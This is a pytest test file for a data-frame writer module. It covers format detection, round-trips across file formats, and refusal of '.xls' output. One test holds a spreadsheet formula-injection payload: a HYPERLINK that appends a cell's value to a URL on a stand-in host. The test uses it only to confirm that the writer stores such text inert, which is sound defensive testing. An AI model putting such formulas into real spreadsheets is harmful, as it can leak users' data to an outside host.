"""Tests for :mod:`wrapkit.io`."""

from __future__ import annotations

import json
from typing import TYPE_CHECKING

import pandas as pd
import pytest

from wrapkit import io

if TYPE_CHECKING:
    from pathlib import Path


@pytest.mark.parametrize(
    ("name", "fmt"),
    [
        ("a.xlsx", "excel"),
        ("a.XLS", "excel"),
        ("a.parquet", "parquet"),
        ("a.json", "json"),
        ("a.csv", "csv"),
        ("a.txt", "csv"),
    ],
)
def test_frame_format(name: str, fmt: str) -> None:
    """The extension picks the format."""
    assert io.frame_format(name) == fmt


def _frame() -> pd.DataFrame:
    """
    Return a frame with a timezone-aware column.

    Returns:
        pd.DataFrame: Two rows.
    """
    return pd.DataFrame(
        {
            "date": pd.to_datetime(["2024-01-01", "2024-01-02"]).tz_localize("UTC"),
            "value": [1.0, 2.0],
        }
    )


def test_write_each_format(tmp_path: Path) -> None:
    """Every format round-trips the values."""
    frame = _frame()
    csv = io.write_frame(frame, tmp_path / "a.csv")
    assert pd.read_csv(csv)["value"].tolist() == [1.0, 2.0]
    xlsx = io.write_frame(frame, tmp_path / "a.xlsx")
    back = pd.read_excel(xlsx, sheet_name="data")
    assert back["value"].tolist() == [1.0, 2.0]
    assert frame["date"].dt.tz is not None  # input untouched
    parquet = io.write_frame(frame, str(tmp_path / "a.parquet"))
    assert pd.read_parquet(parquet)["value"].tolist() == [1.0, 2.0]
    js = io.write_frame(frame, tmp_path / "a.json")
    records = json.loads(js.read_text("utf-8"))
    assert records[0]["value"] == 1.0
    assert records[0]["date"].startswith("2024-01-01T00:00:00")


def test_excel_keeps_formula_text_inert(tmp_path: Path) -> None:
    """Text that starts with ``=`` is stored as text, in cells and headers."""
    import openpyxl

    link = '=HYPERLINK("https://example.invalid/?q="&B2,"open")'
    frame = pd.DataFrame({"=1+1": [link, "plain"], "value": [1.5, 2.0]})
    path = io.write_frame(frame, tmp_path / "a.xlsx")
    sheet = openpyxl.load_workbook(path)["data"]
    cells = [cell for row in sheet.iter_rows() for cell in row]
    assert "f" not in {cell.data_type for cell in cells}
    assert sheet["A1"].value == "=1+1"
    assert sheet["A2"].value == link
    assert sheet["B2"].data_type == "n"
    back = pd.read_excel(path, sheet_name="data")
    assert back["=1+1"].tolist() == [link, "plain"]
    assert back["value"].tolist() == [1.5, 2.0]


def test_write_explicit_format(tmp_path: Path) -> None:
    """An explicit format overrides the extension."""
    path = io.write_frame(_frame(), tmp_path / "a.dat", "json")
    assert json.loads(path.read_text("utf-8"))[1]["value"] == 2.0


@pytest.mark.parametrize("name", ["a.xls", "A.XLS"])
def test_write_frame_refuses_xls(tmp_path: Path, name: str) -> None:
    """Excel output to a ``.xls`` name is refused, and nothing is written."""
    with pytest.raises(ValueError, match=r"\.xlsx"):
        io.write_frame(pd.DataFrame({"a": [1]}), tmp_path / name)
    assert not (tmp_path / name).exists()
